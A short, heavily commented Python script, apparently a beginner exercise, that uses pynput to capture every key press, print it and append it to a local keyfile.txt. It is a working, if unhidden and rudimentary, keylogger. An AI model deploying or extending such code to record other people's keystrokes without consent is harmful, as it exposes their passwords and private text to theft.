from pynput import keyboard

def keyPressed(key): # key is the (on_press=keyPressed) portion of the listener object
    print(str(key)) # outputs key in the console
    with open("keyfile.txt", 'a') as logKey: # opens/creates the keyfile.txt file | 'a' means append/add | logKey is the varaible name the file is assigned to
        try:
            char = key.char
            logKey.write(char) # writes to file
        except:
            print("Error getting char") # errors tend to happen when things like space bar is hit

if __name__ == "__main__": # If the main method is ready (launches when the program starts)
    listener = keyboard.Listener(on_press=keyPressed) # creates an object named listener that passes key strokes to the method keyPressed
    listener.start() # starts the listener
    input() # takes input
    